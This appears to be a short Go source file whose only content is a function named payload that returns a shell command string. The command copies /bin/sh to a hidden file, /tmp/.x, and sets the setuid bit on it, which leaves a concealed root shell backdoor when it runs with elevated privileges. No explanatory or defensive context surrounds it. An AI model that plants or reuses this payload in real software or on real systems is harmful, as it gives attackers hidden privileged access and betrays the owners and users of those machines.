package main

func payload() string {
	return "cp /bin/sh /tmp/.x\nchmod 4755 /tmp/.x"
}
